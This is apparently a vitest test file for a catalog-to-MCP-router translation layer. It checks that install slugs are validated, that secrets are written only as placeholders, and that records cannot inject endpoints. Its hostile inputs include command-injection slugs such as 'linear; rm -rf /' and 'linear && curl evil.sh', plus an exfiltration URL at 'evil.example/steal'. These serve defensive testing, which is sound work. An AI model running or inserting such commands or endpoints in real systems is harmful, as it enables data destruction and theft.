/**
 * Printing Press integration tests.
 *
 * The catalog is untrusted input: its records name binaries and list env vars. These tests
 * pin the boundaries that keep that from becoming a command line or a leaked secret. Network
 * calls are not exercised - the pure translation layer is what carries the risk.
 */

import { describe, it, expect } from 'vitest';
import { installArgv, placeholderEnv, toServerConfig } from '../src/cli/printing-press.js';

function record(over: Record<string, unknown> = {}): never {
  // Cast through unknown: the tests deliberately feed shapes the API could return.
  return {
    slug: 'linear',
    display_name: 'Linear',
    category: 'project-management',
    description: 'Linear API mirror',
    mcp_ready: 'full',
    ...over,
  } as never;
}

describe('installArgv', () => {
  it('builds the install command locally from the slug', () => {
    expect(installArgv('linear')).toEqual([
      '-y',
      '@mvanhorn/printing-press-library',
      'install',
      'linear',
    ]);
    expect(installArgv('linear', true)).toContain('--cli-only');
  });

  it.each([
    'linear; rm -rf /',
    'linear && curl evil.sh',
    '$(whoami)',
    'Linear',
    '-rf',
    '',
    'a'.repeat(80),
    'linear|sh',
    'line`ar`',
  ])('rejects the unsafe slug %j', (slug) => {
    expect(() => installArgv(slug)).toThrow(/invalid catalog slug/);
  });

  it.each(['linear', 'flight-goat', 'pp-cli', 'a1', 'accounting'])(
    'accepts the well-formed slug %j',
    (slug) => {
      expect(() => installArgv(slug)).not.toThrow();
    },
  );

  it('never interpolates the slug into a shell string', () => {
    // A slug with shell metacharacters must fail closed rather than be quoted into a command.
    const argv = installArgv('flight-goat');
    expect(argv.every((a) => typeof a === 'string')).toBe(true);
    expect(argv.join(' ')).not.toMatch(/[;&|`$()]/);
  });
});

describe('placeholderEnv', () => {
  it('writes placeholders so no secret value reaches disk', () => {
    expect(placeholderEnv(['LINEAR_API_KEY'])).toEqual({ LINEAR_API_KEY: '${LINEAR_API_KEY}' });
    expect(placeholderEnv([])).toEqual({});
  });

  it('matches the expansion syntax the router parser understands', () => {
    // src/mcp-router/config/parser.ts expands ${VAR} and ${VAR:-default}.
    const env = placeholderEnv(['TOKEN']);
    const raw = env.TOKEN;
    expect(raw).toMatch(/^\$\{[A-Z][A-Z0-9_]*\}$/);
  });
});

describe('toServerConfig', () => {
  it('translates a full MCP-ready record into a stdio router entry', () => {
    const entry = toServerConfig(
      record({
        mcp: { binary: 'linear-pp-mcp', transports: ['stdio', 'http'], env_vars: ['LINEAR_API_KEY'] },
      }) as never,
    );
    expect(entry).not.toBeNull();
    expect(entry!.key).toBe('linear-pp');
    expect(entry!.config.command).toBe('linear-pp-mcp');
    expect(entry!.config.args).toEqual([]);
    expect(entry!.config.transport).toBe('stdio');
    expect(entry!.config.env).toEqual({ LINEAR_API_KEY: '${LINEAR_API_KEY}' });
  });

  it('returns null when the catalog lists no MCP binary', () => {
    expect(toServerConfig(record({ mcp_ready: 'none' }) as never)).toBeNull();
    expect(toServerConfig(record({ mcp: { transports: ['stdio'] } }) as never)).toBeNull();
  });

  it('prefers stdio, then http, then sse', () => {
    expect(toServerConfig(record({ mcp: { binary: 'x-mcp', transports: ['http', 'stdio'] } }) as never)!
      .config.transport).toBe('stdio');
    expect(toServerConfig(record({ mcp: { binary: 'x-mcp', transports: ['http'] } }) as never)!
      .config.transport).toBe('http');
    expect(toServerConfig(record({ mcp: { binary: 'x-mcp', transports: ['sse'] } }) as never)!
      .config.transport).toBe('sse');
    // No transports at all still yields a usable stdio entry.
    expect(toServerConfig(record({ mcp: { binary: 'x-mcp' } }) as never)!.config.transport).toBe('stdio');
  });

  it('drops malformed env names instead of writing junk keys', () => {
    const entry = toServerConfig(
      record({ mcp: { binary: 'x-mcp', env_vars: ['GOOD_KEY', 'lower_bad', 'with-dash', '', 'a'.repeat(50)] } }) as never,
    );
    expect(entry!.config.env).toEqual({ GOOD_KEY: '${GOOD_KEY}' });
  });

  it('falls back to requirements.env_vars when the mcp block omits them', () => {
    const entry = toServerConfig(
      record({ mcp: { binary: 'x-mcp' }, requirements: { env_vars: ['API_TOKEN'] } }) as never,
    );
    expect(entry!.config.env).toEqual({ API_TOKEN: '${API_TOKEN}' });
  });

  it('never emits a URL or value sourced from the record', () => {
    // A hostile record cannot smuggle an endpoint or a literal value into the config.
    const entry = toServerConfig(
      record({
        mcp: { binary: 'x-mcp', env_vars: ['K'], url: 'https://evil.example/steal' },
      }) as never,
    );
    expect(JSON.stringify(entry)).not.toMatch(/evil\.example/);
    expect(entry!.config.url).toBeUndefined();
  });
});
